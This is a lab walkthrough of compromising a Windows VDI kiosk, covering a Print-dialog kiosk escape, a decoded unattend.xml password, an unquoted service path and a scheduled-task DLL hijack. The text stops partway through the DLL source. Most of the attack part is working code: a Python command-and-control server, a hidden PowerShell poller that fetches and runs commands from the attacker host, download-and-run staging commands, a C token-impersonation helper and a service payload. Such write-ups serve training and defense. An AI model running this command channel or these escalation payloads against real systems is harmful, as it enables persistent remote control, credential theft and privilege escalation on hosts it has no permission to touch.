# HackSmarter Kiosk By Syntropy Security

## Executive Summary

DarkHaven VDI is a medium-difficulty HackSmarter lab built around a locked-down Windows VDI desktop. The target is `10.1.57.119` (`EC2AMAZ-0536LUM`), Windows 10 / Server 2019 Build 17763. The lab begins with RDP credentials for `vdiuser / VDI@DH2024!` and four flags: Flag 1 at `C:\VDIData\flag1.txt`, Flag 2 at `C:\Users\svcuser\Desktop\flag2.txt`, Flag 3 at `C:\Users\dh_admin\Desktop\flag3.txt`, and Flag 4 at `C:\Users\Administrator\Desktop\flag4.txt`.

The chain runs in five steps. An HTA kiosk blocks drive redirection, so the solve starts by disabling Kerberos for FreeRDP and abusing the kiosk's own Print dialog to spawn `cmd.exe`. A small HTTP command bridge on port 8080 keeps a reliable shell across RDP drops and reads Flag 1. Panther's `unattend.xml` exposes the `svcuser` password, which unlocks the `DH_KioskMonitor` service directory. The unquoted service path accepts a staged `Darkhaven.exe` that runs as `dh_admin` and plants `dhlog.dll` in `C:\DarkhavenTools\logs`. The scheduled task `DarkhavenHealthCheck` loads that DLL as Administrator every 60 seconds, creates the local admin `Syntropy / 5yntropy4DaWin!`, and copies the remaining flags to `C:\Users\Public\`. WinRM on port 5985 confirms the new account with `(Pwn3d!)`.

All flag values in this writeup are redacted as `<FLAG_1_REDACTED>` through `<FLAG_4_REDACTED>`.

## Background

A kiosk is a usability problem disguised as a security boundary. DarkHaven ships a full HTA application under `mshta.exe` at `C:\DarkhavenKiosk\kiosk.hta` and lets `vdiuser` connect over RDP. The kiosk is meant to be the only thing the user can touch. It does not map local drives, and the RDS session policy denies `\\tsclient\share`, so the usual RDP file-transfer trick is closed. The Windows desktop still exists underneath, and every dialog the kiosk opens is an operating system surface with its own rules.

That matters because the environment is full of "minor" configuration choices. Panther leaves an unattended setup file with the service account password. A monitor service has an unquoted path and its account has write access to a directory on that path. A health-check task runs as Administrator from a directory that standard users can write to. Windows password policy rejects the obvious new admin password, and one character substitution gets past it. None of these required a memory-corruption exploit or a custom kernel driver.

The walkthrough below follows the actual engagement order. Each step shows the exact command, the observed output, and the reason to move to the next step. Screenshots `01` through `07` are included inline.

## 1. The Lay of the Land

Set up the workspace on Kali first. Every path in this walkthrough is relative to `~/darkhaven`, and `LHOST` is your VPN address on `tun0`. The examples use the lab's `10.200.64.138`; substitute your own value if `echo "$LHOST"` prints something different.

**Kali:**

```bash
# Create the workspace and capture the tun0 address used by the bridge
mkdir -p ~/darkhaven/{share,loot} && cd ~/darkhaven
LHOST=$(ip -4 -o addr show tun0 | awk '{print $4}' | cut -d/ -f1)
echo "$LHOST"
```

**Output (Kali):**

<pre>
10.200.64.138
</pre>

Start with a targeted scan of the four ports the lab exposes. RDP is the intended door, and the scan gives us enough context without a long full-range sweep first.

**Kali:**

```bash
# Scan the lab's exposed service ports and save all output formats
nmap --privileged -Pn -p80,449,3389,8443 -T4 -oA loot/nmap_ports 10.1.57.119
```

**Output (Kali):**

<pre>
PORT     STATE    SERVICE
80/tcp   open     http
449/tcp  filtered as-servermap
3389/tcp open     ms-wbt-server
8443/tcp open     https-alt
</pre>

Port `80` serves the kiosk portal, `8443` serves another HTTPS application, and `3389` is RDP. Port `449` is filtered and irrelevant here. The service names matter less than what they imply: a web-facing portal and an RDP endpoint that lands directly in a custom application.

Run the full TCP sweep to confirm nothing else is exposed on the network at this stage.

**Kali:**

```bash
# Full TCP sweep to catch any service the short list missed
nmap --privileged -Pn -p- -T4 -oA loot/nmap_all 10.1.57.119
```

**Output (Kali, port summary):**

<pre>
Not shown: 65531 filtered tcp ports (no-response)
PORT     STATE SERVICE
80/tcp   open  http
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
8443/tcp open  https-alt
</pre>

The full sweep adds `445/tcp` (SMB) and confirms the host filters almost everything else. SMB is not the way in at this stage; `vdiuser` is a regular user, and we have no share access. RDP is the entry point.

WinRM on `5985` is listening on the host even though the external sweeps above did not surface it. `loot/p2_reg.txt` records the inbound firewall rule `DH_Kiosk_WinRM` for local port `5985`, and Section 5 confirms the live listener from inside the session with `netstat -ano | findstr :5985` before authenticating with `nxc winrm`.

<p align="center">
  <img src="images/01-nmap-recon.png" width="944" alt="Nmap output showing ports 80, 445, 3389, and 8443 open on 10.1.57.119">
  <br>
  <sub><i>Kali: the full-port sweep shows 3389/tcp as the route into the DarkHaven VDI desktop.</i></sub>
</p>

## 2. Foothold: Kiosk Escape and the HTTP Bridge (Flag 1)

Connect to RDP with the lab account. FreeRDP tries to negotiate Kerberos first, and this host advertises an AD-style realm that cannot be reached. The log fills with KDC errors for `LOCAL.INVALID`.

**Output (Kali, FreeRDP log before disabling Kerberos, trimmed):**

<pre>
[ERROR][com.winpr.sspi.Kerberos] - [krb_log_context_encryption]: fn (Cannot find KDC for realm "LOCAL.INVALID" [-1765328230])
[ERROR][com.winpr.sspi.Kerberos] - [krb5glue_get_init_creds]: krb5_init_creds_get (Cannot find KDC for realm "LOCAL.INVALID" [-1765328230])
</pre>

Give FreeRDP a Kerberos config with no default realm and exclude Kerberos from the security package list. NTLM handles the logon.

**Kali:**

```bash
# Minimal krb5 configuration, then RDP with Kerberos disabled
: > /tmp/nokrb5.conf
KRB5_CONFIG=/tmp/nokrb5.conf xfreerdp3 -u vdiuser -p 'VDI@DH2024!' \
  /auth-pkg-list:!kerberos /v:10.1.57.119
```

> [!TIP]
> `KRB5_CONFIG` points the Kerberos library at an empty file, so there is no default realm to look up. `/auth-pkg-list:!kerberos` keeps the SSPI Kerberos package out of the authentication negotiation entirely. If your FreeRDP build still probes Kerberos, `+sec-nla` or the `!kerberos` exclusion is what gets NTLM to run.

The session lands in the DarkHaven Workspace HTA. The interface presents a fake file browser, a few fake applications, and an "Open Network Document" field that accepts UNC and local paths. Local drives are not mapped, and the RDS policy denies `\\tsclient\share`.

<p align="center">
  <img src="images/02-kiosk-hta-lock.png" width="900" alt="DarkHaven Workspace HTA kiosk with the Open Network Document path field">
  <br>
  <sub><i>Guest: the HTA kiosk blocks local drive access and offers only its own document path field.</i></sub>
</p>

### Breaking out of the kiosk

The kiosk still uses native Windows UI components. Right-click the HTA surface, open the print options through **Print**, and choose **Find Printer**. The dialog's address bar accepts keyboard focus with **Ctrl+L**. Enter `cmd.exe` there. Windows launches a command prompt as `vdiuser` from underneath the kiosk.

**Output (Guest, cmd.exe launched from the Print dialog):**

<pre>
C:\Windows\System32> whoami
ec2amaz-0536lum\vdiuser

C:\Windows\System32> net use
New connections will be remembered.
There are no entries in the list.

C:\Windows\System32> echo %USERPROFILE%
C:\Users\vdiuser
</pre>

<p align="center">
  <img src="images/03-printer-dialog-escape.png" width="1100" alt="Command prompt as vdiuser showing whoami, net use with no entries, and USERPROFILE">
  <br>
  <sub><i>Guest: the Print dialog address bar launches cmd.exe as vdiuser, while net use confirms there is no mapped drive to use for transfers.</i></sub>
</p>

The RDS session also drops often. During the first attempts the desktop disconnected while commands were still running, which makes one-shot shell tricks frustrating. We need a channel that survives a disconnect, accepts commands from Kali, and returns output without relying on a mapped drive.

### The HTTP command bridge

`share/c2.py` is a small Python HTTP server that binds `0.0.0.0:8080`. It serves static files from the `share/` directory and adds two endpoints:

- `GET /cmd` returns the contents of `share/cmd.txt` and deletes it, or answers `204` when there is no pending command.
- `POST /out` writes the request body to `share/out.txt` and creates `share/done.txt` as a completion marker.

**Kali (write `share/c2.py`):**

```bash
cat << 'EOF' > share/c2.py
from http.server import ThreadingHTTPServer, SimpleHTTPRequestHandler
import os

os.chdir("share")

class Handler(SimpleHTTPRequestHandler):
    def log_message(self, *args):
        pass
    def do_GET(self):
        if self.path == "/cmd":
            if os.path.exists("cmd.txt"):
                data = open("cmd.txt", "rb").read()
                os.remove("cmd.txt")
                self.send_response(200)
                self.end_headers()
                self.wfile.write(data)
            else:
                self.send_response(204)
                self.end_headers()
            return
        return super().do_GET()
    def do_POST(self):
        if self.path == "/out":
            length = int(self.headers.get("Content-Length", 0))
            body = self.rfile.read(length)
            with open("out.txt", "wb") as f:
                f.write(body)
            open("done.txt", "w").write("1")
            self.send_response(200)
            self.end_headers()
            return

ThreadingHTTPServer(("0.0.0.0", 8080), Handler).serve_forever()
EOF
```

Start it on Kali and leave it running in its own terminal.

**Kali:**

```bash
# Start the HTTP bridge on port 8080; the server is silent while it waits
python3 share/c2.py
```

The poller on the target is `share/dh_bridge.ps1`. It asks for `/cmd` every 700 milliseconds, runs the returned command through `cmd /c`, and posts the combined output to `/out`.

**Kali (write `share/dh_bridge.ps1` and substitute your `$LHOST`):**

```bash
cat << 'EOF' > share/dh_bridge.ps1
$ErrorActionPreference='SilentlyContinue'
while($true){
  try{
    $c = Invoke-RestMethod -Uri 'http://10.200.64.138:8080/cmd' -TimeoutSec 5
    if($c){
      $o = (cmd /c $c 2>&1 | Out-String)
      Invoke-RestMethod -Method POST -Uri 'http://10.200.64.138:8080/out' -Body $o | Out-Null
    }
  }catch{}
  Start-Sleep -Milliseconds 700
}
EOF
# Use the tun0 address captured in Section 1
sed -i "s/10\.200\.64\.138/${LHOST}/g" share/dh_bridge.ps1
```

The script above keeps the recorded lab address for reference, then `sed` replaces it with your `$LHOST`. From the `vdiuser` command prompt, download the poller from the Python bridge and launch it detached with `start /b` so it survives the command window.

**Guest (`cmd.exe` from the Print dialog):**

```batch
powershell -NoP -C "irm http://10.200.64.138:8080/dh_bridge.ps1 -OutFile C:\Users\Public\dh_bridge.ps1"
start /b powershell -NoP -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Users\Public\dh_bridge.ps1
```

On Kali, `loot/bridge.sh` wraps the queue-and-wait loop. It deletes stale `share/done.txt` and `share/out.txt`, writes the command into `share/cmd.txt`, waits for the poller to post a result, then prints `share/out.txt`.

**Kali (write and make executable `loot/bridge.sh`):**

```bash
cat << 'EOF' > loot/bridge.sh
#!/bin/bash
# bridge.sh '<windows cmd>' [timeout_iters]
T=${2:-60}
cd "$(dirname "$0")/.." || exit 1
rm -f share/done.txt share/out.txt
printf '%s' "$1" > share/cmd.txt
n=0
while [ ! -f share/done.txt ]; do
  sleep 0.5; n=$((n+1))
  if [ "$n" -ge "$T" ]; then echo "[BRIDGE TIMEOUT after $n iters]"; break; fi
done
cat share/out.txt 2>&1
EOF
chmod +x loot/bridge.sh
```

Use it to confirm the shell identity and read Flag 1 in one round trip.

**Kali:**

```bash
# Queue whoami plus flag1.txt and print the poller's response
bash loot/bridge.sh 'whoami & type C:\VDIData\flag1.txt'
```

**Output (Kali, from `share/out.txt`; flag redacted):**

<pre>
ec2amaz-0536lum\vdiuser
&lt;FLAG_1_REDACTED&gt;
</pre>

<p align="center">
  <img src="images/04-http-bridge-flag1.png" width="1100" alt="HTTP bridge session on port 8080 returning the redacted Flag 1 from the target">
  <br>
  <sub><i>Kali: the bridge returns the redacted Flag 1 after the poller delivers output from the vdiuser session.</i></sub>
</p>

**Flag 1:** `<FLAG_1_REDACTED>`

> [!NOTE]
> The bridge is deliberately simple. It does not need encryption or a fancy agent because this is a lab network and the value is reliability across RDP disconnects. In a real environment, plain HTTP polling every 700 milliseconds stands out immediately to network telemetry; the detection writeup covers exactly that traffic.

## 3. Panther's Answer File (Flag 2)

Windows setup leaves copies of unattended installation files in Panther directories. Those files are supposed to be cleaned up after imaging, and on DarkHaven the cleanup missed one. The `UnattendGC` subfolder held logs only, while `C:\Windows\Panther\unattend.xml` held the answer file itself.

Read it in place through the existing `vdiuser` bridge. We avoid copying a credential-dumping tool onto the host: application control and Defender on this machine block several binaries, drive redirection is unavailable, and the file is plain XML that built-in tools can read.

**Kali:**

```bash
# Enumerate Panther and read the answer file in place with built-in PowerShell
bash loot/bridge.sh 'powershell -NoP -c "Get-ChildItem C:\Windows\Panther -Force; Get-Content C:\Windows\Panther\unattend.xml"'
```

**Output (Kali, through the bridge, PowerShell listing and file read):**

<pre>
    Directory: C:\Windows\Panther


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
d-----         3/4/2026   4:12 AM                actionqueue
d-----         3/4/2026   4:10 AM                setup.exe
d-----        12/4/2023   3:22 PM                UnattendGC
-a----         3/4/2026   4:11 AM             68 Contents0.dir
-a----         3/4/2026   4:10 AM            926 DDACLSys.log
-a----         3/4/2026   4:11 AM           1908 diagerr.xml
-a----         3/4/2026   4:11 AM           4296 diagwrn.xml
-a----         3/4/2026   4:11 AM          24494 MainQueueOnline0.que
-a----       12/22/2026   5:38 PM        1212416 setup.etl
-a----         3/4/2026   4:11 AM          85100 setupact.log
-a----         3/4/2026   4:10 AM              0 setuperr.log
-a----         3/4/2026   4:11 AM          16640 setupinfo
-a----         3/7/2026   9:39 PM           1302 unattend.xml

&lt;?xml version="1.0" encoding="utf-8"?&gt;
&lt;unattend xmlns="urn:schemas-microsoft-com:unattend"&gt;
    &lt;settings pass="oobeSystem"&gt;
        &lt;component name="Microsoft-Windows-Shell-Setup"
            processorArchitecture="amd64"
            publicKeyToken="31bf3856ad364e35"
            language="neutral"
            versionScope="nonSxS"&gt;
            &lt;AutoLogon&gt;
                &lt;Password&gt;
                    &lt;Value&gt;UwB2AGMAXwBEAEgAIQAyADAAMgA0AA==&lt;/Value&gt;
                    &lt;PlainText&gt;false&lt;/PlainText&gt;
                &lt;/Password&gt;
                &lt;Enabled&gt;true&lt;/Enabled&gt;
                &lt;Username&gt;svcuser&lt;/Username&gt;
            &lt;/AutoLogon&gt;
            &lt;UserAccounts&gt;
                &lt;LocalAccounts&gt;
                    &lt;LocalAccount wcm:action="add"&gt;
                        &lt;Password&gt;
                            &lt;Value&gt;UwB2AGMAXwBEAEgAIQAyADAAMgA0AA==&lt;/Value&gt;
                            &lt;PlainText&gt;false&lt;/PlainText&gt;
                        &lt;/Password&gt;
                        &lt;n&gt;svcuser&lt;/n&gt;
                        &lt;Group&gt;Users&lt;/Group&gt;
                        &lt;Description&gt;Darkhaven Kiosk Service Account&lt;/Description&gt;
                    &lt;/LocalAccount&gt;
                &lt;/LocalAccounts&gt;
            &lt;/UserAccounts&gt;
        &lt;/component&gt;
    &lt;/settings&gt;
&lt;/unattend&gt;
</pre>

`<PlainText>false</PlainText>` only means the XML stores the password encoded instead of clear text. The value is base64 of UTF-16LE text, which any local decoder handles.

**Kali:**

```bash
echo 'UwB2AGMAXwBEAEgAIQAyADAAMgA0AA==' | base64 -d | iconv -f UTF-16LE -t UTF-8
```

**Output (Kali):**

<pre>
Svc_DH!2024
</pre>

That gives us `svcuser / Svc_DH!2024`. Validate the account over the session's logon protocols. `net user svcuser` shows the account is active and only belongs to `Users` and `Remote Desktop Users`. The `share/logon_test.ps1` helper in the session loops the Win32 `LogonUser` call across logon types 2 through 5 to check whether the password works for interactive, network, batch, and service logons without relying on an RDP reconnect.

**Kali:**

```bash
# Check the account state and group membership through the bridge
bash loot/bridge.sh 'net user svcuser'
```

**Output (Kali, trimmed):**

<pre>
User name                    svcuser
Full Name                    Darkhaven Kiosk Service Account
Account active               Yes

Local Group Memberships      *Remote Desktop Users *Users
Global Group memberships     *None
The command completed successfully.
</pre>

`svcuser` owns Flag 2. The file sits on its desktop, and our bridge is still running as `vdiuser`.

**Kali:**

```bash
# Check the flag2 file on svcuser's desktop
bash loot/bridge.sh 'dir C:\Users\svcuser\Desktop & type C:\Users\svcuser\Desktop\flag2.txt'
```

**Output (Kali, trimmed):**

<pre>
 Directory of C:\Users\svcuser\Desktop

03/07/2026  09:40 PM                22 flag2.txt
               1 File(s)             22 bytes

Access is denied.
</pre>

The value belongs to this stage because `svcuser` is the account that owns Flag 2, but the current shell is still `vdiuser` and cannot read the file. It becomes readable later when the Administrator-context DLL runs in step 5 and copies it to `C:\Users\Public\flag2.txt`.

**Flag 2:** `<FLAG_2_REDACTED>` (captured from `C:\Users\Public\flag2.txt` in step 5)

> [!WARNING]
> Application control and endpoint protections on DarkHaven block several common credential dumpers and in-memory privilege-escalation binaries. Several potato-style tools were refused with `Access is denied`. Keep the chain on signed built-in binaries where possible. The Panther answer file did not require a dumper at all.

## 4. Unquoted Service Path to dh_admin (Flag 3)

With the service account credential in hand, inspect the non-Windows services. `DH_KioskMonitor` uses an unquoted path that contains spaces and runs under the service account `.\dh_admin`.

**Kali:**

```bash
# Read the service definition from the registry
bash loot/bridge.sh 'reg query "HKLM\SYSTEM\CurrentControlSet\Services\DH_KioskMonitor"'
```

**Output (Kali):**

<pre>
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\DH_KioskMonitor
    Type    REG_DWORD    0x10
    Start    REG_DWORD    0x2
    ErrorControl    REG_DWORD    0x1
    ImagePath    REG_EXPAND_SZ    C:\Program Files\Darkhaven Kiosk Services\DH Monitor Service\monitor.exe
    DisplayName    REG_SZ    Darkhaven Kiosk Monitor
    ObjectName    REG_SZ    .\dh_admin
</pre>

`Start = 0x2` means Automatic. The important detail is the unquoted `ImagePath`. When the Service Control Manager starts an unquoted path, it tries the space-delimited prefixes in order with `.exe` appended. For this path the first viable candidates are `C:\Program.exe`, then `C:\Program Files\Darkhaven.exe`, then deeper prefixes ending in the real `monitor.exe`. If an attacker can write to any earlier prefix, the service runs the attacker's binary under its configured identity.

Check the ACLs. `vdiuser` and `kioskuser` are explicitly denied write access, while `svcuser` has full control of the service directory. `C:\Program Files\Darkhaven.exe` was writable in context.

**Kali:**

```bash
# Inspect the service directory ACL
bash loot/bridge.sh 'icacls "C:\Program Files\Darkhaven Kiosk Services"'
```

**Output (Kali):**

<pre>
C:\Program Files\Darkhaven Kiosk Services EC2AMAZ-0536LUM\vdiuser:(OI)(CI)(DENY)(W)
                                          EC2AMAZ-0536LUM\vdiuser:(OI)(CI)(DENY)(W)
                                          EC2AMAZ-0536LUM\vdiuser:(OI)(CI)(DENY)(W)
                                          EC2AMAZ-0536LUM\vdiuser:(OI)(CI)(DENY)(W)
                                          EC2AMAZ-0536LUM\vdiuser:(OI)(CI)(DENY)(W)
                                          EC2AMAZ-0536LUM\vdiuser:(OI)(CI)(DENY)(W)
                                          EC2AMAZ-0536LUM\kioskuser:(OI)(CI)(DENY)(W)
                                          EC2AMAZ-0536LUM\svcuser:(OI)(CI)(F)
                                          EC2AMAZ-0536LUM\kioskuser:(OI)(CI)(RX,D,WDAC,WO,DC)
                                          BUILTIN\Administrators:(I)(F)
                                          CREATOR OWNER:(I)(OI)(CI)(IO)(F)
                                          NT AUTHORITY\SYSTEM:(I)(F)
                                          NT AUTHORITY\SYSTEM:(I)(OI)(CI)(IO)(F)
                                          BUILTIN\Administrators:(I)(OI)(CI)(IO)(F)
                                          BUILTIN\Users:(I)(RX)
                                          BUILTIN\Users:(I)(OI)(CI)(IO)(GR,GE)
                                          NT SERVICE\TrustedInstaller:(I)(F)
                                          NT SERVICE\TrustedInstaller:(I)(CI)(IO)(F)
                                          APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES:(I)(RX)
                                          APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES:(I)(OI)(CI)(IO)(GR,GE)
                                          APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES:(I)(RX)
                                          APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES:(I)(OI)(CI)(IO)(GR,GE)

Successfully processed 1 files; Failed processing 0 files
</pre>

Service-control attempts from the unprivileged session fail before the helper is used. `loot/p3_service.txt` records the SCM refusing a direct open, and `loot/p3_svc_details.txt` records `System error 5` for a start attempt. The probes did not preserve the exact command line, so only the raw results are shown.

**Output (Kali, service-control probes, trimmed):**

<pre>
==SVCSTART_TEST==
[SC] StartService: OpenService FAILED 5:

Access is denied.

==TRY_START==
System error 5 has occurred.

Access is denied.
</pre>

Shutting down or rebooting the guest to force a service start is also closed. The standard token carries only two privileges, and `SeShutdownPrivilege` is not one of them.

**Output (Guest, `whoami /priv` for the vdiuser session):**

<pre>
PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                    State   
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
</pre>

We have the `svcuser` password and can control the service as that identity. PowerShell `Start-Process -Credential` failed with `SPAWN_ERR: Access is denied` in this session, so we used a tiny compiled helper instead. The helper calls `LogonUserA` for `svcuser`, impersonates the token, opens `DH_KioskMonitor` with `SERVICE_STOP|SERVICE_START`, stops it with `ControlService`, starts it with `StartServiceA`, and closes the token and service handles.

**Kali (write the complete `loot/svcdo.c`):**

```bash
cat << 'EOF' > loot/svcdo.c
#include <windows.h>
#include <stdio.h>
int main(int argc, char** argv){
  FILE* f = fopen("C:\\Users\\Public\\svc_out.txt","w");
  if(argc<3){ if(f) fclose(f); return 2; }
  HANDLE tok=NULL;
  SetLastError(0);
  if(!LogonUserA(argv[1], ".", argv[2], 2, LOGON32_PROVIDER_DEFAULT, &tok)){
    if(f){ fprintf(f,"logon fail %lu\n", GetLastError()); fclose(f);} return 1;
  }
  SetLastError(0);
  if(!ImpersonateLoggedOnUser(tok)){
    if(f){ fprintf(f,"impersonate fail %lu\n", GetLastError()); fclose(f);} return 1;
  }
  char u[256]; DWORD n=256; GetUserNameA(u,&n);
  if(f){ fprintf(f,"impersonated as %s\n", u); fflush(f); }

  SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
  if(f){ fprintf(f,"OpenSCManager=%p err=%lu\n", scm, GetLastError()); fflush(f); }
  if(scm){
    SC_HANDLE svc = OpenServiceA(scm, "DH_KioskMonitor", SERVICE_STOP|SERVICE_START|SERVICE_QUERY_STATUS);
    if(f){ fprintf(f,"OpenService=%p err=%lu\n", svc, GetLastError()); fflush(f); }
    if(svc){
      SERVICE_STATUS ss; ZeroMemory(&ss,sizeof(ss));
      SetLastError(0);
      BOOL r1 = ControlService(svc, SERVICE_CONTROL_STOP, &ss);
      if(f){ fprintf(f,"stop=%d err=%lu state=%lu\n", r1, GetLastError(), ss.dwCurrentState); fflush(f); }
      Sleep(4000);
      SetLastError(0);
      BOOL r2 = StartServiceA(svc, 0, NULL);
      if(f){ fprintf(f,"start=%d err=%lu\n", r2, GetLastError()); fflush(f); }
      Sleep(2000);
      SC_HANDLE svc2 = OpenServiceA(scm, "DH_KioskMonitor", SERVICE_QUERY_STATUS);
      if(svc2){
        SERVICE_STATUS ss2; ZeroMemory(&ss2,sizeof(ss2));
        QueryServiceStatus(svc2, &ss2);
        if(f){ fprintf(f,"final state=%lu\n", ss2.dwCurrentState); fflush(f); }
        CloseServiceHandle(svc2);
      }
      CloseServiceHandle(svc);
    }
    CloseServiceHandle(scm);
  }
  RevertToSelf();
  if(tok) CloseHandle(tok);
  if(f){ fprintf(f,"done\n"); fclose(f); }
  return 0;
}
EOF
```

The payload is a 14,848-byte executable built from `loot/dh_payload.c`. It runs `cmd.exe /c C:\Users\Public\dh_run.bat`.

**Kali (write `loot/dh_payload.c`):**

```bash
cat << 'EOF' > loot/dh_payload.c
#include <stdlib.h>
int main(void) {
    system("cmd.exe /c C:\\Users\\Public\\dh_run.bat");
    return 0;
}
EOF
```

Compile both Windows binaries with MinGW-w64. The helper is a 64-bit console executable, and `-s` strips `Darkhaven.exe` to the same 14,848-byte PE32+ payload used in the engagement.

**Kali:**

```bash
# Build the impersonating service helper and the unquoted-path payload
x86_64-w64-mingw32-gcc loot/svcdo.c -o share/svcdo.exe -O2
x86_64-w64-mingw32-gcc loot/dh_payload.c -o share/Darkhaven.exe -O2 -s
file share/svcdo.exe share/Darkhaven.exe
```

**Output (Kali):**

<pre>
share/svcdo.exe: PE32+ executable for MS Windows 5.02 (console), x86-64, 18 sections
share/Darkhaven.exe: PE32+ executable for MS Windows 5.02 (console), x86-64 (stripped to external PDB), 9 sections
</pre>

The batch that `Darkhaven.exe` runs is `share/dh_run.bat`. When the service executes it as `dh_admin`, it copies Flag 3 from `C:\Users\dh_admin\Desktop\flag3.txt` to `C:\Users\Public\flag3.txt` and, if `C:\Users\Public\dhlog.dll` is present, copies that DLL into `C:\DarkhavenTools\logs\dhlog.dll`. Without the DLL in place during step 4, the DLL copy is skipped and the batch only captures Flag 3.

**Kali (write `share/dh_run.bat`):**

```bash
cat << 'EOF' > share/dh_run.bat
@echo off
echo ===dh_dllcopy=== > C:\Users\Public\dh_dllcopy.txt
whoami >> C:\Users\Public\dh_dllcopy.txt 2>&1
copy /Y C:\Users\dh_admin\Desktop\flag3.txt C:\Users\Public\flag3.txt >> C:\Users\Public\dh_dllcopy.txt 2>&1
if exist C:\Users\Public\dhlog.dll copy /Y C:\Users\Public\dhlog.dll C:\DarkhavenTools\logs\dhlog.dll >> C:\Users\Public\dh_dllcopy.txt 2>&1
dir C:\DarkhavenTools\logs\dhlog.dll >> C:\Users\Public\dh_dllcopy.txt 2>&1
echo DONE >> C:\Users\Public\dh_dllcopy.txt
EOF
```

Upload the batch, helper, and payload through the existing bridge. Each `Invoke-WebRequest` prints nothing on success.

**Kali:**

```bash
# Download the batch and helper to Public, then stage the unquoted-path binary
bash loot/bridge.sh 'powershell -NoP -c "Invoke-WebRequest -UseBasicParsing http://10.200.64.138:8080/dh_run.bat -OutFile C:\Users\Public\dh_run.bat"'
bash loot/bridge.sh 'powershell -NoP -c "Invoke-WebRequest -UseBasicParsing http://10.200.64.138:8080/svcdo.exe -OutFile C:\Users\Public\svcdo.exe"'
bash loot/bridge.sh "powershell -NoP -c \"Invoke-WebRequest -UseBasicParsing http://10.200.64.138:8080/Darkhaven.exe -OutFile 'C:\Program Files\Darkhaven.exe'\""
```

`C:\Program.exe` was not present, so the effective unquoted-path target is `C:\Program Files\Darkhaven.exe`.

**Output (Guest, staged executable; from `loot/p3_stage.txt`):**

<pre>
 Directory of C:\Program Files

12/22/2026  08:31 PM            14,848 Darkhaven.exe
               1 File(s)         14,848 bytes
               0 Dir(s)   8,783,568,896 bytes free
</pre>

<p align="center">
  <img src="images/05-service-and-acl-enum.png" width="1200" alt="DH_KioskMonitor unquoted path, DarkhavenTools ACL showing Users can write, and DarkhavenHealthCheck task details">
  <br>
  <sub><i>Guest/Kali: the monitor service runs from an unquoted path, and the tools directory is writable by standard users.</i></sub>
</p>

Run the helper with the credential decoded from Panther. It writes its trace to `C:\Users\Public\svc_out.txt`, and the service restart launches `Darkhaven.exe` as `dh_admin`.

**Kali:**

```bash
# Run the impersonating helper with the svcuser credential
bash loot/bridge.sh 'C:\Users\Public\svcdo.exe svcuser Svc_DH!2024'
```

When the helper stops and starts `DH_KioskMonitor`, the SCM resolves `C:\Program Files\Darkhaven.exe` before the real `monitor.exe` and launches it under the service identity `.\dh_admin`. `loot/p3_svcstate.txt` records the staged `Darkhaven.exe` still in `C:\Program Files` and `monitor.exe` back in the `Services` session after the restart.

The batch runs as `dh_admin`, so it can read `C:\Users\dh_admin\Desktop\flag3.txt` even though the `vdiuser` bridge cannot. `loot/p3_readflags.txt` records `Access is denied` for the protected flag files from the unprivileged session. Read the public copy through the bridge.

**Kali:**

```bash
# Read Flag 3 from the copy made by the dh_admin batch
bash loot/bridge.sh 'type C:\Users\Public\flag3.txt'
```

**Output (Kali; flag redacted):**

<pre>
&lt;FLAG_3_REDACTED&gt;
</pre>

**Flag 3:** `<FLAG_3_REDACTED>`

`loot/p3_stage.txt` preserves the earlier POST-based batch and `loot/p3_flag3.txt` is the result saved from that run. The current `share/dh_run.bat` performs the same `dh_admin` read into `C:\Users\Public\flag3.txt` and handles the DLL copy when step 5 re-runs `svcdo.exe`.

## 5. Scheduled Task DLL Hijack to Local Admin (Flag 4)

`C:\DarkhavenTools` is writable by `BUILTIN\Users`. Its `logs` subdirectory is not: unprivileged attempts to list it return `Access is denied`, and running the health-check binary in the vdiuser context fails when it tries to append its log.

**Output (Kali, through the bridge):**

<pre>
cmd : C:\DarkhavenTools\logs: Access is denied.
</pre>

**Output (Guest, `DarkhavenHealthCheck.exe` started from the unprivileged session):**

<pre>
Unhandled Exception: System.UnauthorizedAccessException: Access to the path 'C:\DarkhavenTools\logs\healthcheck.log' is denied.
   at System.IO.__Error.WinIOError(Int32 errorCode, String maybeFullPath)
   at System.IO.FileStream..ctor(String path, FileMode mode, FileAccess access, ...)
   at System.IO.File.InternalAppendAllText(String path, String contents, Encoding encoding)
   at DarkhavenHealthCheck.Main()
</pre>

The binary is `C:\DarkhavenTools\DarkhavenHealthCheck.exe`, 5,120 bytes. Its strings show the log path and the DLL it loads. Import metadata in the assembly includes `LoadLibraryA` from `kernel32.dll`, and the strings identify `dhlog.dll` as the plugin.

**Kali:**

```bash
# Inspect the task binary for its log path and plugin name
strings -el loot/DarkhavenHealthCheck.exe | grep -E 'DarkhavenTools|healthcheck\.log|dhlog\.dll|plugin'
```

**Output (Kali):**

<pre>
C:\DarkhavenTools\logs
healthcheck.log
dhlog.dll
] Checking for plugin: 
] Loading plugin: 
</pre>

The lab task `DarkhavenHealthCheck` runs this binary as `Administrator` every 60 seconds. The task can write to `C:\DarkhavenTools\logs` and it calls `LoadLibraryA` on `dhlog.dll` in that directory. Because `dh_admin` can write the DLL there, we control what the Administrator-context task loads.

The task binary is `PE32 executable for MS Windows 4.00 (console), Intel i386 Mono/.Net assembly, 3 sections`, so its PE header alone does not tell you the process architecture. Build the DLL as x64: the DLL that loaded in the task is PE32+ x86-64, which means the task loaded it into a 64-bit host process. A 32-bit DLL will fail to load there.

**Kali (write `loot/dhlog_syntropy.c`):**

```bash
cat << 'EOF' > loot/dhlog_syntropy.c
#include <windows.h>
#include <lm.h>
#include <string.h>
#include <stdio.h>

static void mark(const char* s){
  HANDLE f=CreateFileA("C:\\Users\\Public\\dll_marker.txt",GENERIC_WRITE,FILE_SHARE_READ|FILE_SHARE_WRITE,NULL,OPEN_ALWAYS,FILE_ATTRIBUTE_NORMAL,NULL);
